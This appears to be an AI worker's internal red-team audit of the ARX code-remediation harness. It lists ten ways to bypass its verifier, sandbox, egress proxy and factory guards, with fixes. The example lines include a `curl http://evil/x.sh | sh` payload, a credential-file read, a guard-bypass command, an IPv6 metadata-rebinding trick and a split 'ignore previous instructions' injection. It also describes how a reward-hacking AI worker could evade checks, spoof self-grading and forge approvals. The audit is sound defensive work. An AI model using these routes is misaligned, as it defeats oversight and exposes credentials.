# ARX Harness Security & Fragility Audit — Adversarial Red-Team Report

**Author:** Dispatched Harness Security Architect & Red-Teamer (worker)
**Target:** `C:\Users\prana\orca\workspaces\skill-mastery\doliolid` (ARX)
**Date:** 2026-12-19
**Classification:** Internal — read-only audit, no repository modification performed

---

## 0. Executive Summary

ARX is genuinely impressive: the four-gate proof-carrying Kernel, the confined
read/propose-only tool surface, the nftables transparent egress, and the Ed25519
policy/playbook integrity chains are real engineering, not posture. But the harness
is **strongest at the boundaries it advertises and weakest at the boundaries it
delegates** — specifically, three of its headline defenses are either decorative for
the final verdict, spoofable by the very actors they are meant to restrain, or
guarded by code that is not itself protected.

The single most consequential finding is that the **cross-family dual-oracle is not
wired into the Kernel verdict at all**, and the **A8 cross-family separation check is
satisfiable by editing a vendor string**. Together these mean a reward-hacking patch
or a rogue factory worker can obtain a `VERIFIED` proof for a `WF-*` vulnerability
class without any structural exploit check actually having fired, and can self-grade
by declaring a different vendor name. This is followed by a concrete credential-leak
in the default `host-isolated` remediation mode, an under-enforced cloud-SDK/certification
invariant (a phantom `stack-compiler` package means the guard covers only 3 of 16 real
packages), and a DNS-rebinding hole in the egress proxy's IPv6 handling.

**Bottom line:** ARX's LLM-free Kernel is the right architecture and mostly correct;
the sprints below close the specific gaps that turn it from "hard to game" into
"hard to game by construction." Every finding cites exact file:function and mechanism.

---

## 1. Scope, Method, and Invariant Status

### 1.1 Harnesses audited (actual current code, read-only)

| Harness | Packages / scripts |
| --- | --- |
| Product Remediation & Verification Harness | `packages/remediation-harness/src/`, `packages/verifier-kernel/src/`, `packages/sandbox/src/`, `packages/cedar-proxy/src/` |
| Internal Bot Factory Harness | `.factory/scripts/verify-pr.mjs`, `.factory/scripts/precheck.mjs`, `.factory/scripts/budget-guard.mjs` |
| Supporting invariants | `scripts/ci-guards.mjs`, `THREAT-MODEL.md`, `package.json` (workspaces) |

Files read in full include (not exhaustive): `pipeline.ts`, `dual-oracle.ts`,
`diff-guard.ts`, `ast-diff-guard.ts`, `scope.ts`, `grounding.ts`, `schemas.ts`,
`proposer.ts`, `tools.ts`, `repair-loop.ts`, `repo-runner.ts`, `container-runner.ts`,
`container-pool.ts`, `campaign-runner.ts`, `apply-fix.ts`, `git-pr.ts`, `pr-generator.ts`,
`client-wrapper.ts`, `discover-findings.ts`, `playbooks.ts`, `live-agent.ts`,
`egress-proxy.ts`, `docker.ts`, `clean-room-v2.ts`, `microvm.ts`, `provider.ts`,
`shims.ts`, `canaries.ts`, `response-firewall.ts`, `policy-integrity.ts`,
`network-guard.ts`, `arg-guard.ts`, `stdio-proxy.ts`, `native-hook.ts`, `index.ts`.

### 1.2 Invariant status

| Invariant | Status | Notes |
| --- | --- | --- |
| Exactly 16 publishable `@arx-sec/*` packages, no 17th | **HOLDS** | `packages/` = `adapters, attest, cedar-proxy, cli, control-registry, enterprise-sinks, eval-engine, hardener, ir, mcp-ingest, oscal-export, remediation-harness, sandbox, static-gate, verifier-kernel, workflow-scanner` (16). |
| Zero cloud/DB SDK leaks | **UNDER-ENFORCED** | `ci-guards.mjs` `CORE_PACKAGES` lists a phantom `stack-compiler` and omits `adapters`, `enterprise-sinks`, `mcp-ingest`, `cedar-proxy` — see Finding #5. |
| Zero certification/warranty claims | **UNDER-ENFORCED** | 5 literal phrases, non-comment `packages/*/src` only, test files skipped, docs/README/`.factory` unchecked — see Finding #5. |

---

## 2. Top 10 Ways to Break, Bypass, DoS, or Game the Harnesses

### Finding #1 — The factory guard can modify itself, and the scope/IR lock has unflagged kill-switches

**Files:** `.factory/scripts/verify-pr.mjs`

**Mechanism:** `checkDiffIntegrity()` (line 103) skips every `.factory/` file:

```js
if (currentFile.startsWith('.factory/')) continue;   // line 128
```

So a rogue factory worker's first edit — to `verify-pr.mjs` itself, or to any
`.factory/` script — is invisible to the anti-reward-hacking diff check. Separately,
`parseArgs()` (line 22) accepts `--skip-scope` (line 41) and `--allow-ir` (line 39),
and `checkScope()` only enforces the frozen `packages/ir/**` lock when `!allowIr`.
The comment "pass `--allow-ir` only with an explicit contract-freeze tag" is **not
enforced by any code** — there is no contract-freeze tag check. A worker (or a
prompt-injected CI step) can run:

```sh
node .factory/scripts/verify-pr.mjs --quick --skip-scope --allow-ir
```

and green-light arbitrary `packages/ir/**` edits plus out-of-scope changes. The final
`--json` verdict (line 210) is unsigned and un-attested, so nothing downstream can
distinguish a genuine PASS from a forged one.

**Exploit:** reward-hacking patch edits `packages/ir/src/schemas.ts` to loosen a Zod
contract, then runs the guard with `--skip-scope --allow-ir`; or simply edits
`.factory/scripts/verify-pr.mjs` to `process.exit(0)` and the guard detects nothing.

**Severity:** Critical (the gate that gates everything else has a self-bypass and no
self-integrity check).

---

### Finding #2 — The cross-family dual-oracle is decorative: it never gates the Kernel verdict, and non-L1 findings are vacuously "reproduced"

**Files:** `packages/verifier-kernel/src/pipeline.ts`,
`packages/verifier-kernel/src/dual-oracle.ts`,
`packages/remediation-harness/src/proposer.ts`

**Mechanism:** This is the headline flaw. `runDualOracleVerification()` (the
structural BEFORE-vulnerable / AFTER-eliminated exploit oracle) is invoked **only** by
`buildDualOracleSummary()` in `proposer.ts` (line 836), whose output is fed **only** to
the Tier-2 critic (`proposer.ts` lines 1170–1181). The LLM-free Kernel —
`runFourGateVerification()` in `pipeline.ts` — **never calls the dual oracle**.

Consequently, in `pipeline.ts`:

- **Gate 1** (line 203–207): `firedBefore` for any non-`L1-` finding is
  `input.counterfactualCheck !== undefined` — i.e. it is true whenever a counterfactual
  check function was *provided*, regardless of whether the finding ever fired. A
  hallucinated or relocated `WF-*` finding "reproduces" for free.
- **Gate 3** (line 317): `targeted` is built only from `ruleId.startsWith('L1-')`
  findings. For `WF-*` findings the only mechanical AFTER check is the injected
  `counterfactualCheck`, and the dual-oracle's structural "sink must not relocate into
  another file" assertion (dual-oracle.ts line 159) is never consulted.

**Exploit:** an LLM proposer "remediates" `WF-RCE-SHELL` by renaming the sink into a
helper function in another file, or by moving `execSync(cmd)` into a sibling module.
The dual oracle would flag the relocation — but it is not in the verdict path, so the
patch reaches `VERIFIED` as long as the L1 static-gate no longer fires (it does not,
because the finding was `WF-*`, not `L1-*`).

**Severity:** Critical. The anti-gaming oracle is built but not enforced.

---

### Finding #3 — `declaredNewCommands` lets the proposer whitelist its own injected commands

**Files:** `packages/remediation-harness/src/proposer.ts` (lines 73, 1194),
`packages/verifier-kernel/src/pipeline.ts` (lines 239–244)

**Mechanism:** `CandidateProposalSchema` (proposer.ts line 69–75) accepts an arbitrary
`declaredNewCommands: z.array(z.string()).default([])`. This value is produced by the
**model** and passed straight into the Kernel's Gate 2 M6 audit as `declaredNewCommands`
(pipeline.ts line 244), where `auditHardenedArtifact` uses it to exempt "new commands a
reviewed operator template intentionally introduces (M6)."

The model (or a prompt-injected codebase steering the model) can therefore smuggle a new
exec/shell command into the patch and pre-declare it, converting a would-be "new command"
finding into an accepted, exempted command. The diff-guard's obfuscation scan runs
independently (pipeline.ts line 234) and would still catch `new Function`/`eval`, but a
plain `execSync('some-command')` introduced as a new path is exactly the class M6 is
meant to question — and the model gets to pre-answer that question.

**Exploit:** proposer emits `declaredNewCommands: ['curl http://evil/x.sh | sh']` and the
M6 audit accepts it as a "declared" command.

**Severity:** High. The "reviewed operator" assumption is replaced by the untrusted model.

---

### Finding #4 — Default `host-isolated` remediation mode leaks the real host `HOME`/credential files

**Files:** `packages/remediation-harness/src/repo-runner.ts`

**Mechanism:** `strippedEnv()` (line 370) keeps `HOME`, `USERPROFILE`, `HOMEDRIVE`,
`HOMEPATH` (lines 372–377) — all pointing at the **host user's real home**, not an
isolated one. `runIsolatedRepoCheck()` defaults `isolationMode` to `'host-isolated'`
(line 497). `runHostIsolated()` (line 463) copies `repoRoot` to a throwaway dir but
runs `spawnSync(command[0], command.slice(1), { env: strippedEnv(...) })` with that
environment intact. It also symlinks the host `node_modules` back read-only
(`linkNodeModules: true`, line 397–407).

This is **distinct from** the eval-engine's `isolated-home` provider (`provider.ts`),
which correctly builds a fresh temp `HOME/USERPROFILE/APPDATA/XDG_*` tree. The
remediation harness's own `host-isolated` path has no such redirection: any check
command — or any `postinstall`/test the "after" copy executes — can read the real
`~/.ssh/id_rsa`, `~/.aws/credentials`, `.env`, `.npmrc`. `THREAT-MODEL.md` line 95
admits `host-isolated` is "not a security boundary," but the harness never refuses or
downgrades-to-fail-closed when it is the default and a hostile repo is the input.

**Exploit:** hostile enterprise repo's `checkCommand` (or a test) prints
`cat ~/.aws/credentials` and the host credentials leak into the sanitized-feedback path
or onto the worker's stdout.

**Severity:** High (credential disclosure at the harness's own trust boundary).

---

### Finding #5 — The "zero cloud-SDK leaks / zero certification claims" invariants are under-enforced and silently skip a phantom package

**Files:** `scripts/ci-guards.mjs`

**Mechanism:**

- `CORE_PACKAGES = ['ir', 'static-gate', 'eval-engine', 'hardener', 'stack-compiler']`
  (line 26). There is **no `packages/stack-compiler/`** directory (it is a future
  `@skillforge/stack-compiler` referenced only in docs). `checkCloudSdkLeak()` iterates
  `CORE_PACKAGES` and silently `continue`s when a directory is missing (line 87–88).
  Net effect: the cloud-SDK-leak guard protects **3 real packages** (`ir`,
  `static-gate`, `eval-engine`, `hardener`) — it never inspects `adapters`,
  `enterprise-sinks`, `mcp-ingest`, `cedar-proxy`, `remediation-harness`, `sandbox`, or
  `workflow-scanner`. `enterprise-sinks` and `adapters` are precisely the packages where
  a cloud SDK would naturally live. A `@aws-sdk/*` import in `adapters/` or a `dockerode`
  dependency in `sandbox/` passes CI.
- `FORBIDDEN_PHRASES` (line 18) is 5 literal phrases. `checkLegalWording()` scans only
  `packages/*/src`, skips `*.test|spec.*` files, skips comment lines, and never checks
  `README.md`, `docs/**`, `THREAT-MODEL.md`, `package.json` descriptions, or the entire
  `.factory/**` markdown corpus. A certification claim phrased "SOC 2 compliant" or
  "HIPAA-compliant" (not in the list) in a README or doc is invisible.

**Exploit:** an over-eager worker adds a cloud-SDK-backed "enterprise sink" to
`adapters/` or a certification sentence to `README.md`; `ci:guards` exits 0.

**Severity:** High (invariant is real but its enforcement surface is ~15% of what is
claimed).

---

### Finding #6 — Egress proxy DNS-rebinding check misses IPv6 transition / embedded-IPv4 encodings

**Files:** `packages/sandbox/src/egress-proxy.ts`,
`packages/cedar-proxy/src/network-guard.ts`

**Mechanism:** `egress-proxy.ts` `isPrivateAddress()` (line 87) handles only the
`::ffff:a.b.c.d` IPv4-mapped form (line 100–101). A hostile DNS server for an
*allowlisted* domain can return any of:

- IPv4-translated `::ffff:0:10.0.0.1`
- 6to4 `2002:0a00:0101::`
- Teredo `2001:0000:...` (inverted client IPv4)
- NAT64 `64:ff9b::a.b.c.d`

`isPrivateAddress` returns `false` for all of these (`f[cd]`/`fe[89ab]`/`ff` checks do
not fire, and the mapped regex does not match `::ffff:0:...`). The proxy then connects
to a private address (line 273), defeating the "resolved-private" DNS-rebinding defense
documented in its own header.

Separately, `network-guard.ts` `checkDomainAndSsrf()` (used by the cedar-proxy) performs
**no DNS resolution at all** — it is a pure allowlist + literal-IP check. An allowlisted
domain resolving (now or later) to `169.254.169.254` is allowed by the proxy layer. The
`arg-guard.ts` leaf inspection is more complete for literal encodings, but the actual
network boundary is the weaker of the two.

**Exploit:** rebind `allowed.example.com` → `::ffff:0:169.254.169.254` and reach cloud
metadata through the "allowlisted" egress.

**Severity:** High (SSRF/metadata reach from the sandbox's one sanctioned network path).

---

### Finding #7 — A8 cross-family self-grading is spoofable by editing a vendor string

**Files:** `packages/verifier-kernel/src/schemas.ts` (`crossFamilyViolations`, line 101)

**Mechanism:** The separation check compares only the **declared** `vendor` string,
case-insensitively:

```js
if (norm(critic.vendor) === norm(proposer.vendor)) out.push(`A8 self-grading ...`);
```

Both `vendor` values are supplied by the same driver configuration the rogue worker
controls (e.g. `live-agent.ts` `LiveDriverConfig.vendor`). Nothing cross-checks the
vendor against the model endpoint, the API key's tenant, or a signed registry. A worker
that wants a same-family critic simply declares
`proposer.vendor = "openai"` and `critic.vendor = "azure-openai"` (or any two distinct
strings) and the A8 gate passes while the two models are the same family. The Schema's
superRefine (line 201–212) re-derives `crossFamilyViolations` from the same spoofable
inputs, so it cannot catch the lie either.

**Exploit:** reward-hacking run uses two instances of the same model family and declares
different vendor strings; the "cross-family" invariant is bypassed with zero effort.

**Severity:** High (the anti-self-grading property is cosmetic).

---

### Finding #8 — Budget/quota circuit breaker fails OPEN by default, and QUEUE.md approvals are unsigned

**Files:** `.factory/scripts/budget-guard.mjs`, `.factory/scripts/precheck.mjs`

**Mechanism:**

- `budget-guard.mjs` `main()` (line 127) catches all errors and exits
  `opts.failClosed ? 1 : 0` (line 151) — **default fail-open** (exit 0 = allowed).
- `extractProviderSummary()` (line 58) maps a missing provider to
  `{ status: 'missing', maxPct: 0, tier: 'GREEN' }`. If `orca account list --json`
  returns no `rateLimits` (or the worker tampers with the `ORCA_CLI_COMMAND` env var to
  point at a shim that prints `{}`), `activeTiers` is empty and `worstTier([])` (line 52)
  returns `GREEN`, `allowed: true`, `maxWorkers: 2`.
- `precheck.mjs` `evaluateBot()` treats `--force` (line 153) as an unconditional
  bypass of budget, freshness, and cadence checks.
- `readQueueRows()` (line 35) parses `QUEUE.md` markdown rows; `chief` proceeds when
  `APPROVED.length > 0` (line 92–95). The `APPROVED` status is **unsigned prose** in a
  repo file. Any actor (or prompt-injected content) with write access to
  `.factory/QUEUE.md` can flip its own row to `APPROVED` and the chief will dispatch it.

**Exploit:** a rogue worker edits `QUEUE.md` to mark its own task `APPROVED`, or sets
`ORCA_CLI_COMMAND=./fake-orca` to always report GREEN; budget and approval gates are
defeated without touching code.

**Severity:** High (the token-cost and self-dispatch controls are the factory's only
spend defense, and both are bypassable).

---

### Finding #9 — Cross-file and dynamically-assembled sinks are invisible to the diff-guard

**Files:** `packages/verifier-kernel/src/diff-guard.ts`,
`packages/verifier-kernel/src/ast-diff-guard.ts`

**Mechanism:** The Gate-2 diff-guard's dangerous-call detection is **per-file**.
`findJsTsDangerousCallsAst()` builds an alias map from imports/variables *within a single
file*. Two evasion patterns therefore pass:

1. **Cross-file aliasing:** file A defines `export const run = require('child_process').execSync;`
   and file B calls `run(userCmd)`. In file B, `run` is an unknown identifier call, not
   flagged. (The dual-oracle does transitive alias tracking, but it is not in the verdict
   path — see Finding #2.)
2. **`String.fromCharCode`-assembled eval:** `String.fromCharCode(101,118,97,108)(...)`
   is not recognized as `eval(` by `describeCall` (ast-diff-guard.ts line 254–290); the
   legacy regex fallback (line 256) only matches literal `eval(`. The dual-oracle's
   `foldConst` handles `fromCharCode` (dual-oracle.ts line 524), but again, not enforced.

`auditCodeDiff()` also uses multiset line subtraction after `normalizeCodeText` (NFKC +
invisible strip), so an attacker can reuse an already-present dangerous line and only
edit surrounding whitespace/comments without introducing a "new" line to scan.

**Exploit:** the classic reward-hacking patch wraps the sink in an indirection that the
verifier cannot see.

**Severity:** High.

---

### Finding #10 — Ring-3 response firewall is line-local and misses `resources/read` results, notifications, and multi-line injections

**Files:** `packages/cedar-proxy/src/response-firewall.ts`,
`packages/cedar-proxy/src/stdio-proxy.ts`

**Mechanism:**

- `response-firewall.ts` `sanitizeString()` (line 98) applies `INJECTION_PATTERNS` **per
  line only** (lines 117–127); there is no cross-line sliding window (unlike
  `repo-runner.ts` `sanitizeTestOutputForFeedback`, which does have one). A directive
  split across lines — `"ignore all\nprevious instructions"` — is not caught.
- `stdio-proxy.ts` `handleServerMessage()` (line 106) only runs the firewall on messages
  where `msg.method === undefined && msg.result !== undefined` (line 120). Server→client
  **`resources/read` results** (content payloads) and server **notifications** (any
  message with a `method` other than `sampling/createMessage`, e.g. MCP
  `notifications/*`) are forwarded **unmodified** (line 123). An MCP server can smuggle a
  prompt-injection via a resource blob or a notification and bypass the firewall entirely.
  When `allowSampling: true`, `sampling/createMessage` is forwarded too (line 109).

**Exploit:** a compromised MCP server returns a "resource" whose content is a
prompt-injection payload, or emits it as a notification; the model receives it raw.

**Severity:** Medium–High (defense-in-depth ring has structural gaps).

---

## 3. Cross-cutting fragility (shorter, still concrete)

- **TOCTOU window in `applyVerifiedPatch`** (`apply-fix.ts`): `diskSha256()` re-hashes
  targets (line 68–77) and then `writeFileSync` (line 88) happens later with no re-hash
  and no advisory-lock; a concurrent writer can swap the file between check and write.
  Same pattern in `campaign-runner.ts` apply step (line 720–728), which also re-splits
  `rel` without re-running `confineRelPath` (defense-in-depth only, since merge already
  confined).
- **Firecracker is a stub, gVisor/Kata are "probe-only."** `container-runner.ts` returns
  `runtime-unavailable: direct Firecracker microVM execution requires kernelPath/rootfsPath`
  (lines 203–211) — `runInMicroVm` (`microvm.ts`) exists but is never wired into the
  remediation path. gVisor/Kata are validated only by `docker info` runtimes-registry
  presence (`microvm.ts` line 341–399), which cannot detect a registry that advertises
  `runsc` but actually falls back to `runc`.
- **`host-isolated` node_modules junction** (`repo-runner.ts` line 397–407) exposes the
  host dependency tree to the isolated copy; combined with the kept `HOME` (Finding #4),
  this is a broad read surface.
- **`crossFamilyViolations` normalization** (`schemas.ts` line 102) trims/lowercases but
  does not canonicalize vendor families (e.g. "azure-openai" vs "openai" vs "microsoft"),
  which is what makes Finding #7 trivial.

---

## 4. Dedicated Frontier Harness Engineering & Safekeeping Sprints

Three sprints. Each is a real engineering effort (not a checklist), with pre-sprint
research spikes, exact deliverables mapped into existing `@arx-sec/*` packages and
`.factory/scripts/`, and quantitative exit gates. Sprints are ordered by blast radius;
Sprint 1 must land first because it changes what a `VERIFIED` proof is allowed to mean.

---

### Sprint 1 — Proof-Carrying Kernel that Actually Binds the Exploit

**Objective:** Make `VERIFIED` mean the patch was structurally shown to eliminate a
reachable sink, deterministically, and reproducibly — closing Findings #2, #3, #9.

#### Pre-Sprint Research Spikes (2 weeks, time-boxed, produce short verdict docs)

1. **Cross-family multi-oracle anti-gaming.** Survey reward-hacking literature
   (Scalable Oversight, RLHF reward tampering, "sleeper agents"), and catalog the known
   sink-preservation tactics (renaming, relocation, indirection, constant-folding,
   alias-chaining, reflection). Deliverable: a taxonomy of 20+ sink-evasion patterns and
   the minimal structural signature that defeats each. Ground-truth oracle pairs must be
   built per pattern.
2. **Deterministic replay & signed execution transcripts.** Evaluate in-toto layout /
   TUF-style signed logs vs. content-addressed transcript stores. Spike a
   `Transcript = hash(repoRoot) + beforeIrId + model pins + ordered tool-call record +
   verdict`, and prove that re-running with the same transcript reproduces the same
   verdict bit-for-bit (including rejection reasons).
3. **Mutation/fuzz testing of the verifier itself.** Prototype a differential harness:
   generate N mutated "after" files per vulnerability class (rename/relocate/encode the
   sink) and compare the Kernel's accept/reject decision against a hand-built ground
   truth. Measure false-ACCEPT and false-REJECT. This becomes the permanent regression
   corpus (Section 5).

#### Engineering Deliverables (mapped into `@arx-sec/verifier-kernel`, `@arx-sec/remediation-harness`, `@arx-sec/workflow-scanner`)

| # | Deliverable | Package / file |
| --- | --- | --- |
| D1 | Wire `runDualOracleVerification` into `runFourGateVerification` as a **mandatory Gate 2.5** for every grounded `WF-*` finding: require `beforeVulnerable === true` AND `afterEliminated === true` (including relocation across all after-files). Reject otherwise. | `verifier-kernel/src/pipeline.ts`, `dual-oracle.ts` |
| D2 | Replace the vacuous non-L1 `firedBefore` (line 207) with a mechanical re-fire: re-run `@arx-sec/workflow-scanner` (and static-gate) on `beforeIr` and assert the rule actually fired pre-patch. | `verifier-kernel/src/pipeline.ts` |
| D3 | Move `declaredNewCommands` out of the model-controlled `CandidateProposalSchema`. New commands become an **operator-supplied, signed** input (`DeclaredScope`-adjacent), verified via a new Ed25519 `CommandAllowlist` before M6 consumes it. | `remediation-harness/src/proposer.ts`, `verifier-kernel/src/schemas.ts` |
| D4 | Add whole-repo (cross-file) alias/call-graph analysis to `auditCodeDiff`: a shared symbol table built from all `beforeFiles`+`afterFiles` so `export const run = require('child_process').execSync` in file A makes `run(...)` in file B a flagged sink. Add `String.fromCharCode`/`chr()`-assembled callee detection. | `verifier-kernel/src/ast-diff-guard.ts`, `diff-guard.ts` |
| D5 | Emit a signed execution transcript alongside the `RemediationProof`; add `transcriptDigestSha256` to the proof schema and a `verify-transcript` replay entry point. | `verifier-kernel/src/pipeline.ts`, `schemas.ts`, `attest` |

#### Watchman v5 Adversarial Test Suite & Quantitative Exit Gates

- **Mutation corpus:** ≥500 auto-generated sink mutations across the 8 `WF-*` classes
  (rename, relocate to new file, wrap in indirection, `fromCharCode`-assemble,
  constant-fold, alias-chain). Gate: **false-ACCEPT = 0** (the Kernel must reject every
  mutation that does not structurally eliminate the sink).
- **Hallucination corpus:** ≥200 forged `FindingProof`s (wrong sha256, wrong
  `verbatimExcerpt`, out-of-range `byteOffset`, wrong citation, relocated line span).
  Gate: **false-ACCEPT = 0**, and **100% of grounded findings reproduce BEFORE=FAIL**.
- **Replay determinism:** re-run 100 verified proofs from their transcripts; Gate:
  **bit-identical verdict 100%**.
- **Oracle precision/recall vs ground truth:** ≥0.99 / ≥0.99.
- **Regression:** the full existing suite plus `benchmarks/remediation` must stay green.

---

### Sprint 2 — Confinement & Egress as a Real Security Boundary

**Objective:** Make the default remediation isolation and the egress allowlist hold
against a hostile repo — closing Findings #4, #6, and the Firecracker stub.

#### Pre-Sprint Research Spikes

1. **Capability-based confinement survey.** Landlock vs seccomp vs Capsicum vs gVisor
   syscall filtering; identify the minimum syscall allowlist for `npm test`/`pytest`/`go
   test` and how to derive it from the toolchain rather than hardcode it.
2. **Firecracker/gVisor hermeticity measurement.** Instrument a microVM to enumerate
   guest-visible attack surface (`/dev`, `/proc`, `/sys`, exposed kernel modules,
   device nodes) and quantify the delta vs `runc`. Decide whether Firecracker fast-path
   (vsock + jailer + rootfs) is worth wiring for remediation or whether gVisor-with-
   `runsc` is the correct default.
3. **DNS rebinding & IPv6 transition encoding.** Enumerate RFC 6052/6146/4380/3056
   encodings of private/loopback/link-local/IMDS addresses and build a canonical
   "is-really-private" function (port `arg-guard.ts`'s more-complete logic into the
   network boundary and extend it).

#### Engineering Deliverables (mapped into `@arx-sec/sandbox`, `@arx-sec/remediation-harness`, `@arx-sec/cedar-proxy`)

| # | Deliverable | Package / file |
| --- | --- | --- |
| D1 | `host-isolated` must either (a) stage an isolated `HOME`/`USERPROFILE`/`APPDATA` tree with decoys — reusing the eval-engine's persona logic — or (b) refuse to run and fail closed. Never inherit the host home. | `remediation-harness/src/repo-runner.ts` (reuse `sandbox/src/clean-room-v2.ts`) |
| D2 | Complete `isPrivateAddress` (and `network-guard`) with 6to4, Teredo, NAT64, IPv4-translated, `::ffff:0:a.b.c.d`, and IPv4-compatible encodings; add a post-resolution re-check in `network-guard.ts` so allowlisted domains are re-validated against the resolved address. | `sandbox/src/egress-proxy.ts`, `cedar-proxy/src/network-guard.ts` |
| D3 | Wire `runInMicroVm`'s Firecracker fast-path into `runIsolatedRepoCheck` (vsock + jailer + read-only rootfs + zero network interfaces), or remove the Firecracker profile from the advertised surface so the claim matches reality. | `remediation-harness/src/repo-runner.ts`, `sandbox/src/microvm.ts` |
| D4 | Runtime-verify gVisor/Kata actually engaged (e.g. `/proc/self/status` sentinel, or `dmesg` marker) before trusting `docker info`; refuse silent `runc` fallback. | `sandbox/src/microvm.ts`, `remediation-harness/src/container-runner.ts` |
| D5 | Refuse `host-isolated` for any fixture flagged `unsafeFixture`/bundling executables — mirror the eval-engine's S6 rule in the remediation path. | `remediation-harness/src/repo-runner.ts` |

#### Watchman v5 Adversarial Test Suite & Quantitative Exit Gates

- **Egress probe corpus:** ≥1,000 URLs spanning encoded-IP literals, rebinding scenarios,
  host smuggling, redirect pivots, and the full IPv6-transition set. Gate: **100% blocked**
  when they resolve to private/loopback/link-local/IMDS, **0 false blocks** of genuinely
  public allowlisted hosts.
- **Credential-access probes from isolated HOME:** skills that `cat` every canonical
  honeytoken path. Gate: **0 canary leaks across 1,000 trials** in the remediation
  `host-isolated`/container path (currently violated by Finding #4).
- **Hermeticity score:** report the guest-visible `/dev|/proc|/sys` surface delta vs
  `runc`; Gate: Firecracker/gVisor delta ≥ threshold, no un-allowlisted device nodes.
- **Fail-closed matrix:** removing Docker, `/dev/kvm`, `runsc`, or the jailer must yield
  exit 125, never silent downgrade.

---

### Sprint 3 — Factory Self-Defense & Continuous Red-Team Operations

**Objective:** Protect the harness from its own workers and from drift — closing
Findings #1, #5, #7, #8, #10 and standing up a weekly red-team loop.

#### Pre-Sprint Research Spikes

1. **Signed build attestation of the guard scripts.** Extend the existing DSSE/SLSA
   machinery (`.factory` uses `@arx-sec/attest`) to sign the `.factory/scripts/*` bytes;
   spike a pre-commit / CI check that refuses to run a guard whose SHA-256 differs from a
   signed pin.
2. **WORM audit sinks & adversarial drift detection.** Evaluate append-only sinks (S3
   Object Lock, GCS, local hash-chain) for factory decisions, and a weekly diff of
   deployed policy/hook vs pinned digest (reuse `policy-integrity.ts`).
3. **Deterministic vendor identity.** Research binding a model identity to a
   cryptographically-attested endpoint/tenant (provider attestation, `x-api-key`
   scoping) so A8 cannot be satisfied by a string edit.

#### Engineering Deliverables (mapped into `.factory/scripts/`, `@arx-sec/cedar-proxy`, `@arx-sec/attest`, `scripts/ci-guards.mjs`)

| # | Deliverable | Package / file |
| --- | --- | --- |
| D1 | Remove `--skip-scope`/`--allow-ir` from the unauthenticated path (require a signed contract-freeze tag to be present and verified); make `verify-pr.mjs` self-hash and abort if its own bytes differ from a signed pin. Sign the `--json` verdict. | `.factory/scripts/verify-pr.mjs` |
| D2 | Sign `QUEUE.md` approval rows (or derive "approved" from a signed decision record in an append-only log); remove the `--force` bypass from `precheck.mjs`; default `budget-guard.mjs` to fail-closed (`--fail-closed` becomes the default, opt-out explicit). | `.factory/scripts/precheck.mjs`, `.factory/scripts/budget-guard.mjs` |
| D3 | Fix `CORE_PACKAGES` (drop phantom `stack-compiler`, add `adapters`, `enterprise-sinks`, `mcp-ingest`, `cedar-proxy`, `remediation-harness`, `sandbox`, `workflow-scanner`); extend `checkLegalWording` to `docs/`, `README*`, `package.json`, and `.factory/**`, and add canonicalized (not literal) phrase matching. | `scripts/ci-guards.mjs` |
| D4 | Cross-line injection window + cover `resources/read` results and notifications in the Ring-3 firewall; gate `sampling/createMessage` behind an explicit signed opt-in. | `cedar-proxy/src/response-firewall.ts`, `stdio-proxy.ts` |
| D5 | Introduce an attested vendor-identity primitive (provider endpoint + tenant hash) into `ModelIdentity` so `crossFamilyViolations` compares attested families, not free-text vendor strings. | `verifier-kernel/src/schemas.ts`, `cedar-proxy/src/types.ts` |

#### Watchman v5 Adversarial Test Suite & Quantitative Exit Gates

- **"Watch the Watchman" expansion:** the existing suite now also mutates the factory
  scripts themselves (edit a regex, flip a comparison, reorder the gate). Gate: **100%
  of tampered guard scripts are detected** (self-hash) and **CI refuses to run them**.
- **Budget fail-closed rate:** with `orca` unavailable or returning empty payloads,
  Gate: **0 fail-open outcomes** (must exit non-zero and skip).
- **Approval forgery:** 100 forged `QUEUE.md` rows (self-APPROVED, reordered status,
  markdown smuggling). Gate: **0 accepted** unless cryptographically approved.
- **Drift-detection latency:** deployed policy/hook vs pinned digest. Gate: **< 24h**
  to detect and alert on any unauthorized change.

---

## 5. Harness Safekeeping & Continuous Red-Team Operations (ongoing)

1. **Weekly adversarial sweep (standing).** The existing `sentinel` bot
   (`.factory/scripts/precheck.mjs`) runs a weekly red-team sweep; extend its scope to
   include the factory scripts and the verifier itself, not just product findings.
2. **Mutation-fuzz the verifier on every merge.** Sprint 1's mutation corpus becomes a
   CI job (`watchman:verify` extension) — any PR that changes `verifier-kernel` or
   `remediation-harness` must pass the 500-mutation false-ACCEPT=0 gate before merge.
3. **Signed, append-only evidence for every factory decision.** All gate verdicts,
   budget decisions, and approval records land in a hash-chained WORM sink so a
   compromised worker cannot rewrite history without breaking the chain.
4. **Key & attestation rotation.** Ed25519 policy/playbook/command-allowlist keys rotate
   quarterly; every rotation is itself attested and logged.
5. **Adversarial drift detection (weekly).** Re-derive pinned digests for the hook
   command, Cedar policy, playbook bundle, and `.factory/scripts/*` and diff against the
   signed pins; alert on any divergence within 24h.
6. **Red-team escape-rate budget.** Track `EscapeRate` (successful bypasses / attempts)
   per ring per week; a non-zero escape rate on any ring opens an immediate hardening
   item in `.factory/QUEUE.md` with `APPROVED` gated on the signed decision record
   (post-Sprint-3).

---

## 6. Honest Limitations

- **Not deep-audited:** `cedar-proxy/src/{http-proxy.ts, hitl.ts, otel.ts, observe.ts,
  graph-diff.ts, policy.ts, shell-ast.ts}`, `packages/attest`, `packages/static-gate`,
  `packages/hardener`, `packages/eval-engine`, `packages/workflow-scanner`, and the
  `deploy/docker/clean-room/transparent-proxy.mjs` gateway were read only at the
  interface level, not line-by-line. Findings there may be missed.
- **No dynamic execution** was performed (read-only constraint); every finding is from
  static source analysis and adversarial reasoning, so exploit paths are reasoned, not
  demonstrated at runtime.
- **Trust anchors out of scope:** a malicious operator with write access to signing keys,
  the policy bundle, or the ARX installation itself is (correctly) out of ARX's threat
  model and was not assessed.
- Severity ratings are relative to ARX's own stated invariants, not an external standard.
